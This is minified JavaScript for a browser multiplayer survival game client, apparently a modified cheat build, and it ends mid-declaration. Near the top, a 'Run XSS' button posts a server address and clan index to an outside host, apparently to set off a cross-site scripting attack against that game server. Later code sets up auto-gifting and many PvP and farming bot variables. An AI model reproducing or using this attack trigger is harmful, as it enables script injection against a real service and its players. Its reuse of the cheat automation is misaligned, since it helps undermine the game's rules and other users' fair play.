hQ.Register({type: "folder", label: "XSS", open: !1});
hQ.Register([{
    type: "select",
    label: "Clan",
    options: ["Clan 0", "Clan 1", "Clan 2", "Clan 3"],
    object: xY,
    property: "clanIdx",
    onChange: () => O6()
}, {
    type: "button", label: "Run XSS", action: async () => {
        let J = X6();
        if (!J) return;
        try {
            await fetch("https://xngst.com/xss", {
                method: "POST",
                headers: {"Content-Type": "application/json"},
                body: JSON.stringify({server: J, clan: xY.clanIdx})
            })
        } catch (Q) {
        }
    }
}], {folder: "XSS"});
if (S.autoSend) g5();
if (!localStorage.ZOOM || isNaN(localStorage.ZOOM)) localStorage.ZOOM = 1.5;
window.addEventListener("keydown", function (J) {
    if (J.key === "+") localStorage.ZOOM = Math.max(1, +localStorage.ZOOM - 0.05), S.zoom = +localStorage.ZOOM;
    if (J.key === "-") localStorage.ZOOM = +localStorage.ZOOM + 0.05, S.zoom = +localStorage.ZOOM
});

function l0(J) {
    return J === "goldFarmed" || J === "maxGold"
}

var z5 = I6(9000);

function I6(J) {
    return {snow: 0.2 * J, desert: 0.8 * J, river: [0.5 * J - 300, 0.5 * J + 300]}
}

function R5(J) {
    return !(!J || J.length !== 36) && /^[0-9a-f]{8}-[0-9a-f]{4}-[0-5][0-9a-f]{3}-[089ab][0-9a-f]{3}-[0-9a-f]{12}$/i.test(J)
}

var oJ = ["#ff3529", "#34fc32", "#32dffc", "#dd39ff"];

function P5(J, Q = "") {
    return J.replace(/(‍|​|  | |᠎| | | | | | | | | | | |​| | |　|﻿|̇|\s|\r|\t|\n)/g, Q).slice(0, 12)
}

function L5() {
    return {
        timePlayed: 0,
        gamesPlayed: 0,
        totalKills: 0,
        playersKilled: 0,
        cowsKilled: 0,
        ducksKilled: 0,
        pigsKilled: 0,
        bearsKilled: 0,
        projectilesFired: 0,
        projectileKills: 0,
        spikeKills: 0,
        foodEaten: 0,
        bombsExploded: 0,
        bombKills: 0,
        woodFarmed: 0,
        stoneFarmed: 0,
        foodFarmed: 0,
        goldFarmed: 0,
        maxWood: 0,
        maxStone: 0,
        maxFood: 0,
        maxGold: 0,
        maxKills: 0,
        weaponSwings: 0,
        blocksPlaced: 0,
        blocksDestroyed: 0,
        maxGoldGenSpeed: 0,
        chatSent: 0,
        maxTimeAlive: 0,
        timeJoined: Math.floor(Date.now() / 1000 / 60 / 60)
    }
}

function E6(J) {
    return J.timePlayed / 120 + J.playersKilled / 200 + (J.totalKills - J.playersKilled) / 12000 + (J.woodFarmed + J.foodFarmed + J.stoneFarmed) / 200000 + J.goldFarmed / 1e7 + Math.min(3, J.timePlayed / 15)
}

var v = {
    SCREEN_HEIGHT_REF: 400,
    MAP_BOUND_REF: 13500,
    MAX_NICKNAME_LENGTH: 16,
    MAP_SIZE_REF: 9000,
    ITEMIDS: u0,
    MAX_CHAT_LENGTH: 40,
    TICK_RATE_REF: 30,
    SCREEN_WIDTH_REF: 800,
    PROTOCOL_VERSION: 337,
    MAX_USERNAME_LENGTH: 12,
    PING_REF: 250,
    MAX_CLAN_NAME_LENGTH: 10,
    clan_colors: oJ
};
console.log("running...");
var dY = [{
        name: "Angst",
        desc: "A very pro poooo player",
        url: "https://www.youtube.com/channel/UCZs-_I1U3F_Fh-JNoeAfIDA"
    }], EY = document.querySelector(".featured"), T6 = document.querySelector(".featured-name"),
    k6 = document.querySelector(".featured-desc"), TY = Math.floor(Math.random() * dY.length);

function openExternalLink(J) {
    if (typeof J != "string") return;
    let Q;
    try {
        Q = new URL(J, window.location.href)
    } catch (Y) {
        return
    }
    if (Q.protocol !== "http:" && Q.protocol !== "https:") return;
    let Y = Q.toString();
    if (window.location.protocol === "file:" || window.location.hostname === "localhost" || window.location.hostname === "127.0.0.1") {
        window.location.assign(Y);
        return
    }
    let $ = window.open("", "_blank", "noopener,noreferrer");
    if (!$) {
        window.location.assign(Y);
        return
    }
    try {
        $.opener = null
    } catch (H) {
    }
    try {
        $.location.replace(Y)
    } catch (H) {
        $.location.href = Y
    }
}

function j5() {
    let J = dY[TY];
    if (TY = (TY + 1) % dY.length, J) D(T6, J.name), D(k6, J.desc), EY.onclick = function () {
        openExternalLink(J.url), j5()
    }, EY.style.display = ""; else EY.style.display = "none"
}

j5();
document.querySelector(".export-btn").onclick = function () {
    window.prompt(`Copy and store it safely.
WARNING: You will lose your account if you lose it.`, J7)
};
document.querySelector(".import-btn").onclick = function () {
    let J = window.prompt(`Enter account ID below.
WARNING: Make sure to export your current account before proceeding.`);
    if (J) {
        if (!R5(J)) return alert("Invalid account.");
        if (localStorage.playerId = J, h) try {
            h.close()
        } catch (Q) {
        }
    }
};
var mY = document.querySelector(".alert");
mY.style.display = "none";
var w6 = document.querySelector(".alert-title"), b6 = document.querySelector(".alert-info"),
    r = Math.random() + "-" + Math.random(), t = document.createElement("div"),
    r0 = [["Move", "ASWD or Arrow Keys"], ["Look Around", "Mouse Move"], ["Auto Attack", "E"], ["Attack", "Spacebar or Left Click"], ["Chat", "Enter"], ["Sprint", "Shift"], ["Select Item", "Number Keys 0-9, V, B"], ["Select Food", "Q"], ["Select Spike", "R"], ["Select Windmill", "G"], ["Select Trap", "C"], ["Show Hitboxes", "P"], ["Toggle Kill Feed", "/"], ["Expand Minimap", "M or Hover Minimap"], ["Toggle Night Mode", "L"], ["Toggle Clans", "J"], ["Toggle Shop", "H"], ["Accept Clan Join Req", "T"], ["Reject Clan Join Req", "Y"], ["Toggle Clan Chat", "N"], ["Close Dialogs", "Escape"]],
    NQ = document.querySelector(".leaderboard"), oY = NQ.querySelector(".dialog-content"),
    A5 = document.querySelector(".leaderboard-btn"), GQ = document.createElement("select");
GQ.style.position = "absolute";
GQ.style.pointerEvents = "none";
GQ.style.visibility = "hidden";
document.body.appendChild(GQ);
var M5 = document.createElement("option");
GQ.appendChild(M5);
var FQ = NQ.querySelector("select");
FQ.onchange = function () {
    let J = this.selectedOptions[0];
    if (J) M5.innerText = J.innerText, FQ.style.width = GQ.offsetWidth + "px";
    D5()
};
var f6 = document.querySelector(".num-accounts"), EJ;
var PROFILE_QUICK_IDS = ["adler00"];

function D5() {
    if (!EJ) return;
    oY.innerHTML = "";
    for (let Y = 0; Y < PROFILE_QUICK_IDS.length; Y++) {
        let $ = PROFILE_QUICK_IDS[Y];
        if (!$) continue;
        t.innerHTML = `
		<div class="slot link">
			<span></span>
			<span></span>
		</div>
		`;
        let H = t.children[0], [F, G] = H.children;
        H.onclick = function (q) {
            yQ(q) || q0($)
        };
        D(F, "@" + YY($) + " (" + $ + ")"), D(G, "quick"), oY.appendChild(H)
    }
    let J = FQ.value, Q = Array.isArray(EJ[J]) ? EJ[J] : [];
    for (let Y = 0; Y < Q.length; Y++) {
        let [$, H] = Q[Y];
        t.innerHTML = `
		<div class="slot">
			<span></span>
			<span></span>
		</div>
		`;
        let F = t.children[0], [G, q] = F.children;
        if ($) F.classList.add("link"), F.onclick = function (K) {
            yQ(K) || q0($)
        };
        D(G, Y + 1 + ". " + ($ ? YY($) + " (" + $ + ")" : "Unnamed")), D(q, X5(J, H)), oY.appendChild(F)
    }
}

var n0 = 0;

function q0(J) {
    console.log("Requesting profile for ID:", J), YJ - n0 < 1000 || (n0 = YJ, w(new Uint8Array([z.iAccountDataReq, ...new TextEncoder().encode(J)])), O("Requesting " + J + "'s profile..."))
}

window.requestId = q0;

function h6() {
    oY.innerHTML = `<div class="slot full">
		<span stroke="Getting data..."></span>
	</div>`
}

h6();
var lY = 0, rY = 0;

function K0() {
    A5.classList.remove("active"), pJ.classList.remove("show"), NQ.classList.remove("show")
}

setInterval(function () {
    if (!MY) return;
    let J = document.querySelector(".scoreboard-title");
    if (J) {
        let Y = KY.querySelector(".active span");
        if (Y) D(J, "Leaderboard " + Y.getAttribute("stroke"))
    }
    let Q = Date.now();
    if (w(new Uint8Array([z.iPing])), nJ(), uJ.classList.contains("show") && Q - rY > 1000) w(new Uint8Array([z.iAccountDataReq])), rY = Q;
    if (NQ.classList.contains("show") && Q - lY > 1000) w(new Uint8Array([z.iGlbReq])), lY = Q
}, 1000);
A5.onclick = function () {
    this.classList.toggle("active"), pJ.classList.toggle("show"), NQ.classList.toggle("show")
};
NQ.querySelector(".dialog-close").onclick = function () {
    K0()
};
var zY = document.querySelector(".controls"), g6 = zY.querySelector(".dialog-content"),
    C5 = document.querySelector(".controls-btn");
for (let J = 0; J < r0.length; J++) {
    let Q = r0[J], [Y, $] = Q;
    t.innerHTML = `<div class="slot">
		<span stroke="` + Y + `"></span>
		<span stroke="` + $ + `"></span>
	</div>`, g6.appendChild(t.children[0])
}

function z0() {
    C5.classList.remove("active"), pJ.classList.remove("show"), zY.classList.remove("show")
}

C5.onclick = function () {
    this.classList.toggle("active"), pJ.classList.toggle("show"), zY.classList.toggle("show")
};
zY.querySelector(".dialog-close").onclick = function () {
    z0()
};
var uJ = document.querySelector(".profile"), EQ = uJ.querySelector(".dialog-content"),
    v6 = document.querySelectorAll(".menu-overlay"), pJ = v6[0], O5 = document.querySelector(".profile-btn");

function aJ() {
    GJ.classList.remove("show")
}

pJ.onclick = function () {
    if (GJ.classList.contains("show")) return aJ();
    R0(), z0(), K0()
};
var $Q = document.querySelector(".username-area"), RY = $Q.querySelector("input");
RY.onkeypress = function (J) {
    return J.keyCode !== 32
};
RY.maxLength = v.MAX_USERNAME_LENGTH;
var S5 = $Q.querySelector(".claim-btn"), nY;
S5.onclick = function () {
    let J = P5(RY.value);
    if (J) {
        if (J.length < 3) return O("Username too short.");
        nY = J, w(new Uint8Array([z.iClaimUsername, ...new TextEncoder().encode(J)])), O("Checking...")
    } else O("Username can't be blank.")
};
var GJ = document.querySelector(".user-profile"), TQ = GJ.querySelector(".dialog-content"),
    u6 = GJ.querySelector(".dialog-close");
u6.onclick = function () {
    aJ()
};
var y6 = [s0(EQ), s0(TQ)];

function s0(J) {
    t.innerHTML = `<div class="stat level-stat">
		<div class="level-bar" style="width: 0"></div>
		<div class="level-text" stroke="Level 0"></div>
	</div>`;
    let Q = t.children[0];
    J.appendChild(Q);
    let Y = Q.children[0];
    J.resetBar = function () {
        Y.style.display = "none", Y.offsetWidth, Y.style.display = ""
    };
    let $ = 0;
    return J.updateColor = function () {
        Y.style.backgroundColor = Z6($)
    }, function (H) {
        let F = E6(H);
        if (F !== $) J.resetBar();
        $ = F, Y.style.width = F % 1 * 100 + "%", D(Q.children[1], "Level " + Math.floor(F))
    }
}

var MQ = L5();
for (let J in MQ) {
    let Y = function ($) {
        t.innerHTML = `<div class="stat">
			<span class="stat-name" stroke="` + Q + `"></span>
			<span class="stat-value" stroke="0"></span>
		</div>`;
        let H = t.children[0];
        return H.setValue = function (F) {
            D(H.children[1], X5(J, F))
        }, $.appendChild(H), H
    }, Q = p6(J);
    if (J !== "timeJoined") {
        let $ = document.createElement("option");
        $.value = J, $.innerText = Q, FQ.appendChild($)
    }
    MQ[J] = [Y(EQ), Y(TQ)]
}

function X5(J, Q) {
    return J === "timeJoined" ? new Date(Q === 0 ? Date.now() : 1000 * Q * 60 * 60).toLocaleDateString("en", {
        year: "numeric",
        day: "2-digit",
        month: "2-digit"
    }) : J === "timePlayed" || J === "maxTimeAlive" || J === "bonkTime" ? b5(1000 * Q * 60, !0) : WJ(Q)
}

function p6(J) {
    let Q = J.replace(/([A-Z])/g, " $1");
    return Q.charAt(0).toUpperCase() + Q.slice(1)
}

function R0() {
    if (uJ.classList.contains("show")) O5.click(r)
}

FQ.value = "goldFarmed";
FQ.onchange();
O5.onclick = function () {
    if (this.classList.toggle("active"), pJ.classList.toggle("show"), uJ.classList.toggle("show"), uJ.classList.contains("show")) EQ.resetBar(), EQ.scrollTop = 0
};
uJ.querySelector(".dialog-close").onclick = function () {
    R0()
};
RJ[-1] = {};
var kQ = 1, I5 = 0;

function YY(J) {
    if ((J = P5(J, "-")).match(/Zert/gi) && J.length !== 4 && J.indexOf(">") === -1) J = "Fake" + J;
    return J
}

window.cu = YY;
var x6 = P0(v0), d6 = P0(V), PJ = getComputedStyle(document.body).fontFamily;

function P0(J) {
    let Q = {};
    for (let Y in J) Q[J[Y]] = Y;
    return Q
}

var $Y = function () {
        let J = !1;
        var Q = navigator.userAgent || navigator.vendor || window.opera;
        if (/(android|bb\d+|meego).+mobile|avantgo|bada\/|blackberry|blazer|compal|elaine|fennec|hiptop|iemobile|ip(hone|od)|iris|kindle|lge |maemo|midp|mmp|mobile.+firefox|netfront|opera m(ob|in)i|palm( os)?|phone|p(ixi|re)\/|plucker|pocket|psp|series(4|6)0|symbian|treo|up\.(browser|link)|vodafone|wap|windows ce|xda|xiino|android|ipad|playbook|silk/i.test(Q) || /1207|6310|6590|3gso|4thp|50[1-6]i|770s|802s|a wa|abac|ac(er|oo|s\-)|ai(ko|rn)|al(av|ca|co)|amoi|an(ex|ny|yw)|aptu|ar(ch|go)|as(te|us)|attw|au(di|\-m|r |s )|avan|be(ck|ll|nq)|bi(lb|rd)|bl(ac|az)|br(e|v)w|bumb|bw\-(n|u)|c55\/|capi|ccwa|cdm\-|cell|chtm|cldc|cmd\-|co(mp|nd)|craw|da(it|ll|ng)|dbte|dc\-s|devi|dica|dmob|do(c|p)o|ds(12|\-d)|el(49|ai)|em(l2|ul)|er(ic|k0)|esl8|ez([4-7]0|os|wa|ze)|fetc|fly(\-|_)|g1 u|g560|gene|gf\-5|g\-mo|go(\.w|od)|gr(ad|un)|haie|hcit|hd\-(m|p|t)|hei\-|hi(pt|ta)|hp( i|ip)|hs\-c|ht(c(\-| |_|a|g|p|s|t)|tp)|hu(aw|tc)|i\-(20|go|ma)|i230|iac( |\-|\/)|ibro|idea|ig01|ikom|im1k|inno|ipaq|iris|ja(t|v)a|jbro|jemu|jigs|kddi|keji|kgt( |\/)|klon|kpt |kwc\-|kyo(c|k)|le(no|xi)|lg( g|\/(k|l|u)|50|54|\-[a-w])|libw|lynx|m1\-w|m3ga|m50\/|ma(te|ui|xo)|mc(01|21|ca)|m\-cr|me(rc|ri)|mi(o8|oa|ts)|mmef|mo(01|02|bi|de|do|t(\-| |o|v)|zz)|mt(50|p1|v )|mwbp|mywa|n10[0-2]|n20[2-3]|n30(0|2)|n50(0|2|5)|n7(0(0|1)|10)|ne((c|m)\-|on|tf|wf|wg|wt)|nok(6|i)|nzph|o2im|op(ti|wv)|oran|owg1|p800|pan(a|d|t)|pdxg|pg(13|\-([1-8]|c))|phil|pire|pl(ay|uc)|pn\-2|po(ck|rt|se)|prox|psio|pt\-g|qa\-a|qc(07|12|21|32|60|\-[2-7]|i\-)|qtek|r380|r600|raks|rim9|ro(ve|zo)|s55\/|sa(ge|ma|mm|ms|ny|va)|sc(01|h\-|oo|p\-)|sdk\/|se(c(\-|0|1)|47|mc|nd|ri)|sgh\-|shar|sie(\-|m)|sk\-0|sl(45|id)|sm(al|ar|b3|it|t5)|so(ft|ny)|sp(01|h\-|v\-|v )|sy(01|mb)|t2(18|50)|t6(00|10|18)|ta(gt|lk)|tcl\-|tdg\-|tel(i|m)|tim\-|t\-mo|to(pl|sh)|ts(70|m\-|m3|m5)|tx\-9|up(\.b|g1|si)|utst|v400|v750|veri|vi(rg|te)|vk(40|5[0-3]|\-v)|vm40|voda|vulc|vx(52|53|60|61|70|80|81|83|85|98)|w3c(\-| )|webc|whit|wi(g |nc|nw)|wmlb|wonu|x700|yas\-|your|zeto|zte\-/i.test(Q.substr(0, 4))) J = !0;
        return J
    }(),
    m6 = /(ipad|tablet|(android(?!.*mobile))|(windows(?!.*phone)(.*touch))|kindle|playbook|silk|(puffin(?!.*(IP|AP|WP))))/.test(navigator.userAgent.toLowerCase()),
    L0 = document.querySelector(".chat-btn"), k = document.getElementById("canvas"), N = k.getContext("2d"),
    E5 = document.querySelector(".continue-btn");
E5.onclick = function () {
    hJ.classList.add("show"), hJ.classList.remove("show"), gJ.style.display = SJ.style.display = "none", o.style.display = "", o.appendChild(sJ), o.appendChild(GJ), WQ.classList.add("show")
};
var o6 = document.querySelectorAll(".joystick");
o6.forEach((J) => J.style.display = "none");

function l6() {
}

document.body.classList.add($Y ? "mobile" : "desktop");
document.onmousemove = function (J) {
    yQ(J) || (rQ = J.clientX * window.devicePixelRatio, nQ = J.clientY * window.devicePixelRatio, HY = !1, A && y7(Math.atan2(J.clientY - window.innerHeight / 2, J.clientX - window.innerWidth / 2)))
};
window.onmouseup = k.onmousedown = function (J) {
    if (yQ(J)) return;
    let Q = J.type === "mousedown";
    if (J.button === 2) HY = Q;
    p5("mouse" + J.button, Q)
};
var rQ, nQ, HY = !1, j0 = document.querySelector(".minimap");
j0.setAttribute("style", "--w:-" + (1 - v.MAP_SIZE_REF / v.MAP_BOUND_REF) + "em;");
var sQ = document.querySelector(".minimap-dot"), FY = document.querySelector(".minimap-cross");
FY.style.display = "none";
var T5 = document.querySelector(".play-btn"), hJ = document.querySelector(".circle"),
    PY = document.querySelector(".nickname");
PY.maxLength = v.MAX_NICKNAME_LENGTH;
PY.value = localStorage.nickname || "";
PY.oninput = function () {
    localStorage.nickname = this.value
};
var r6 = null, YQ = document.querySelector(".ads");

function k5() {
    if (WQ.classList.contains("show")) WQ.classList.remove("show"), hJ.classList.add("show"), hJ.classList.remove("show"), o.style.display = "none", gJ.style.display = "", YQ.style.display = "none", gJ.appendChild(sJ), gJ.insertBefore(GJ, DJ)
}

var iQ = !0, LQ = localStorage.censorEnabled !== "false";
LQ = !0;

function w5() {
    k5();
    let J, Q = PY.value.trim().slice(0, v.MAX_NICKNAME_LENGTH), Y = 0;
    if (Q) Q = Q.slice(0, 16), J = new TextEncoder().encode(Q), Y = J.length;
    let $ = new Uint8Array(2 + Y), H = 0;
    if ($[H++] = z.joinGame, $[H++] = HQ, Y !== 0) for (let F = 0; F < Y; F++) $[H++] = J[F];
    w($), nJ()
}

T5.onclick = function () {
    if (!WQ.classList.contains("show")) return;
    w5()
};
var o = document.querySelector(".menu"), gJ = document.querySelector(".hud"),
    SJ = document.querySelector(".score-overlay"), i0 = [SJ, gJ, o, YQ];
SJ.style.background = "rgba(0,0,0,0)";
SJ.style.pointerEvents = "none";
var MJ = 1, wQ = 1;

function n6() {
    wQ = Math.max(k.width / (2 * v.SCREEN_WIDTH_REF), k.height / (2 * v.SCREEN_HEIGHT_REF)), MJ = Math.max(window.innerWidth / 1366, window.innerHeight / 657) * ($Y && !m6 ? 1.4 : 1);
    for (let J = 0; J < i0.length; J++) {
        let Q = i0[J], Y = MJ;
        Q.style.transform = "scale(" + Y + ")", Q.style.transformOrigin = "0 0", Q.style.width = window.innerWidth / Y + "px", Q.style.height = window.innerHeight / Y + "px"
    }
}

function b5(J, Q) {
    let Y = [Math.floor(J / 3600000), Math.floor(J % 3600000 / 60000), Math.floor(J % 60000 / 1000)],
        $ = ["h", "m", "s"], H = "", F = Q ? 1 : 2;
    for (let G = 0; G <= F; G++) {
        let q = Y[G];
        if (q > 0 || G == F) H += q + $[G] + " "
    }
    return H
}

var DQ = [], gQ = document.querySelector(".item-counts"), qJ = ["food", "wood", "stone", "gold"];

function A0(J) {
    for (let Q = 0; Q < qJ.length; Q++) {
        let Y = qJ[Q], $ = document.createElement("div");
        $.className = "item-count";
        let H = document.createElement("span");
        H.className = Y + "-count";
        let F = document.createElement("div");
        F.className = "item-icon", LY(F, Y === "gold" ? V.goldStone : V[Y]), $.appendChild(F), $.appendChild(H), J.appendChild($)
    }
}

function LY(J, Q) {
    let Y = qQ(J);
    if (Q === V.goldStone || Q === V.stone) Y.scale = 0.9; else if (Q === V.food) Y.scale = 0.8; else Y.scale = 0.7;
    Y.angle = Math.PI / 2, Y.userRender = function ($) {
        b0($, Q, 40, 4, !1, !1, !1)
    }
}

A0(gQ);
var vQ = document.querySelector(".reward"), s6 = vQ.querySelector(".item-counts"), i6 = vQ.querySelector(".timer");
A0(s6);
var sY = {
    KeyQ: 4,
    KeyR: 5,
    KeyG: 7,
    KeyC: 6,
    Digit1: 0,
    Digit2: 1,
    Digit3: 2,
    Digit4: 3,
    Digit5: 4,
    Digit6: 5,
    Digit7: 6,
    Digit8: 7,
    Digit9: 8,
    Digit0: 9,
    KeyV: 10,
    KeyB: 11
}, c6 = P0(sY), WY = document.querySelector(".items");
for (let J = 0; J < $J.length; J++) {
    let Q = $J[J];
    if (Q.showInSlot !== !1) f5(Q)
}

function f5(J, Q = WY, Y, $) {
    let H = document.createElement("div");
    if (H.className = "item", J.el = H, Y = Y === void 0 ? c6[J.id] : Y, J.subItems) {
        let W = document.createElement("div");
        Q.appendChild(W);
        let Z = document.createElement("div");
        Z.className = "sub-items", W.appendChild(Z), Z.innerHTML = '<div class="arrow"></div>', Z.querySelector(".arrow").onclick = function () {
            Z.classList.toggle("show")
        };
        for (let L = 0; L < J.subItems.length; L++) f5(J.subItems[L], Z, Y, H);
        W.appendChild(H)
    } else Q.appendChild(H);
    let F = qQ(H), G = J.name;
    if (F.scale = 0.6, J.placeBlock !== void 0) G = J.placeBlock, F.y = -4; else F.x = J.uiX || 0, F.y = J.uiY || 0, F.scale *= J.uiScale || 1, F.angle = J.uiAngle || (J.isFood ? -Math.PI / 2 : -3 * Math.PI / 4);
    if (F.userRender = function (W) {
        b0(W, G, 40, 4, !0, !1, !1)
    }, G === V.display) F.userRender = function (W) {
        dJ(W, G, 40, !0, !1)
    }, F.forceRender = !0;
    let q = document.createElement("span");
    if (q.className = "item-name", D(q, J.name), H.appendChild(q), Y) {
        let W = document.createElement("span");
        W.className = "item-key", D(W, "[" + (Y.startsWith("Digit") ? Y.slice(5) : Y.slice(3)) + "]"), H.appendChild(W)
    }
    H.setActive = function () {
        let W = WY.querySelector(".active");
        if (W) W.classList.remove("active");
        this.classList.add("active")
    }, H.addEventListener("click", function () {
        if (H.parentNode.classList.contains("sub-items")) {
            let W = H.parentNode, Z = document.createElement("span");
            W.insertBefore(Z, H);
            let L = H.parentNode.parentNode, T = L.querySelector(":scope > .item");
            L.appendChild(H), W.insertBefore(T, Z), Z.remove(), W.classList.remove("show")
        }
        if (!J.isWeapon && (J.woodCost && ZQ < J.woodCost || J.stoneCost && VQ < J.stoneCost || J.foodCost && UQ < J.foodCost || J.goldCost && vJ < J.goldCost)) O("Not enough resources"); else x5(J.id)
    });
    let K = [], B, P;
    if (J.woodCost > 0) K.push([V.wood, J.woodCost]);
    if (J.stoneCost > 0) K.push([V.stone, J.stoneCost]);
    if (J.foodCost > 0) K.push([V.food, J.foodCost]);
    if (J.goldCost > 0) K.push([V.goldStone, J.goldCost]);
    if (J.isFood) P = "Food", B = "#94fa50"; else if (J.isWeapon) P = "Weapon", B = "#ff6b6b"; else P = "Block", B = "#40d1ff";
    let R = document.createElement("div");
    if (R.className = "tooltip", R.innerHTML = `
	<div class="tooltip-title" stroke="` + J.name + `"></div>
	<div stroke="` + P + '" style="color: ' + B + `"></div>
	<div class="tooltip-desc" stroke="` + J.desc + `"></div>
	`, H.appendChild(R), K.length > 0) {
        let W = document.createElement("div");
        W.className = "item-counts", R.appendChild(W);
        for (let Z = 0; Z < K.length; Z++) {
            let [L, T] = K[Z], g = document.createElement("div");
            W.appendChild(g), g.className = "item-count";
            let p = document.createElement("div");
            p.className = "item-icon", LY(p, L), g.appendChild(p);
            let x = document.createElement("span");
            D(x, T), g.appendChild(x)
        }
    }
}

function qQ(J, Q) {
    J.style.position = "relative";
    let Y = document.createElement("canvas");
    J.appendChild(Y);
    let $ = Y.getContext("2d");
    return Y.style.position = "absolute", Y.style.left = Y.style.top = "0", Y.angle = 0, Y.scale = 1, Y.x = 0, Y.y = 0, Y.userRender = Q, Y.forceRender = !1, Y.render = function () {
        $.save(), $.clearRect(0, 0, Y.width, Y.height);
        let H = Y.width / 64, F = Y.height / 90 * Y.scale;
        $.translate(Y.width / 2 + Y.x * H, Y.height / 2 + Y.y * H), $.scale(F, F), $.rotate(Y.angle), Y.userRender($), $.restore()
    }, Y.resize = function () {
        let H = Y.parentNode.getBoundingClientRect();
        if (H.height === 0 || H.width === 0) return;
        let F = H.width * MJ * window.devicePixelRatio, G = H.height * MJ * window.devicePixelRatio;
        if (Y.w === F && Y.h === G) return Y.forceRender && F > 0 && G > 0 && Y.render();
        Y.w = F, Y.h = G, Y.width = H.width * MJ * window.devicePixelRatio, Y.height = H.height * MJ * window.devicePixelRatio, Y.style.width = "100%", Y.style.height = "100%", Y.render()
    }, Y.dispose = function () {
        Y.remove();
        let H = DQ.indexOf(Y);
        if (H > -1) DQ.splice(H, 1)
    }, DQ.push(Y), Y
}

function h5() {
    k.width = window.innerWidth * window.devicePixelRatio, k.height = window.innerHeight * window.devicePixelRatio, n6()
}

window.onresize = function () {
    h5(), B6()
};
h5();
var M0 = document.querySelector(".shop-btn");

function KQ() {
    uQ.classList.remove("show"), M0.classList.remove("active")
}

M0.onclick = function () {
    uQ.classList.toggle("show"), this.classList.toggle("active"), iJ(), cJ(), kJ(), aJ()
};
var uQ = document.querySelector(".shop"), kY = uQ.querySelector(".dialog-content"),
    a6 = uQ.querySelector(".dialog-close");
a6.onclick = function () {
    KQ()
};
var l = {}, c0 = S.autoSend, CQ = null;

function g5() {
    if (CQ) return;
    CQ = setInterval(() => {
        if (!A || !A.clanName) return;
        let J = Math.floor(S.autoSendTargetIdx);
        if (J >= i.children.length) return;
        let Q = i.children[J];
        if (!Q || Q.isMe) return;
        let Y = [UQ, ZQ, VQ, vJ], $ = 0, H = 3, F = [];
        for (let K = 0; K < 4; K++) if (Y[K] > 0) $ |= 1 << K, H += 4, F.push(Y[K]);
        if ($ === 0) return;
        let G = new DataView(new ArrayBuffer(H)), q = 0;
        G.setUint8(q++, z.iGift), G.setUint8(q++, J), G.setUint8(q++, $);
        for (let K of F) G.setUint32(q, K), q += 4;
        w(new Uint8Array(G.buffer))
    }, 5000)
}

function _6() {
    if (CQ) clearInterval(CQ), CQ = null
}

var OQ = null, mQ = 0, d8 = S.autoHeal, E8 = null, P8 = null, autoHealLastHealth = 1, autoHealLastDamageAt = 0, autoHealBurstUntil = 0, botControlEnabled = S.botControl, pvpBotEnabled = S.pvpBot, bodyguardBotEnabled = S.bodyguardBot, bountyBotEnabled = S.bountyBot, trainBotEnabled = S.trainBot,
    botControlLoop = null, botWanderX = 0, botWanderY = 0, botWanderUpdatedAt = 0, botLastTrapAt = 0, botLastSpikeAt = 0,
    botPlan = "balanced", botPlanAt = 0, botStrafe = 1, botStrafeAt = 0, botLastX = null, botLastY = null, botLastPosAt = 0,
    botStuckSince = 0, botInTrapSince = 0, botInTrapWasBig = !1, botTrapBreakLearn = 0, botUnstuckUntil = 0, botUnstuckX = 0, botUnstuckY = 0, botRoutine = "none",
    botWoodStart = 0, botStoneStart = 0, botSitUntil = 0, botPostUntil = 0, botTrapX = null, botTrapY = null,
    botTrapDecision = null, botTrapExpectedX = null, botTrapExpectedY = null, botTrapSeekUntil = 0, botPrevHealth = 1,
    botForcedPvpUntil = 0, botPlaceHoldType = "", botPlaceHoldUntil = 0, botTrackedEnemyId = -1, botTrackedEnemyX = 0,
    botTrackedEnemyY = 0, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0, botAimSmoothX = 0, botAimSmoothY = 0, botFoodHoldSince = 0, botTrapSpikeStep = 0, botSpikeLearn = 0, botLastBoostAt = 0, botBoostCooldownUntil = 0, botBoostUsedOnce = !1, botBoostRideUntil = 0, botBoostRideX = 0, botBoostRideY = 0, botBoostPadX = 0, botBoostPadY = 0, botBoostPadUntil = 0, botBoostSpikeLearn = 0, botBoostSpikeEvalUntil = 0, botBoostSpikeEvalStartHealth = 1, botLastBatAt = 0, botBatKnockUntil = 0, botLastTrapSwordAt = 0, botPostTrapSwordUntil = 0, botTrapRingLock = "", botTrapRingLockTargetId = -1, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0, botWaterTrackingBypass = !1, botWaterFightAvoid = !1, botBoostTempAutoAttack = !1,
    botSpikeEvalUntil = 0, botSpikeEvalTargetId = -1, botSpikeEvalTargetHealth = 1, botTrapLearn = 0,
    botTrapEvalUntil = 0, botTrapEvalTargetId = -1, botTrapEvalTargetHealth = 1, botCombatLearn = 0, botMusketEvalUntil = 0, botMusketEvalTargetId = -1, botMusketEvalTargetHealth = 1, botMusketEvalContext = "", botMusketEvalDist = 0, botMusketShotAt = 0, botMusketAimLearn = 0, botMusketFailStreak = 0,
    botFightTargetId = -1, botFightPrevEnemyHealth = 1, botFightPrevSelfHealth = 1, botFightLastLearnAt = 0, botFightUnderperformSince = 0, botFightLastPenaltyAt = 0, botFightMistakeLearnAt = 0, botFightSuccessStreak = 0, botFightFailStreak = 0, botContinuousDamageLearn = 0, botContinuousDamageTargetId = -1, botContinuousDamageUntil = 0, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0,
    botHealLearn = 0, botHealEvalUntil = 0, botHealEvalStartHealth = 1, botHealEvalThreat = !1, botLastHealActionAt = 0, botLastHealPulseAt = 0, botForceHealUntil = 0,
    botDangerLearn = 0, botDangerLastHealth = 1, botDangerLastDamageAt = 0, botDangerTypeLearn = Object.create(null), botDangerTypeDecayAt = 0,
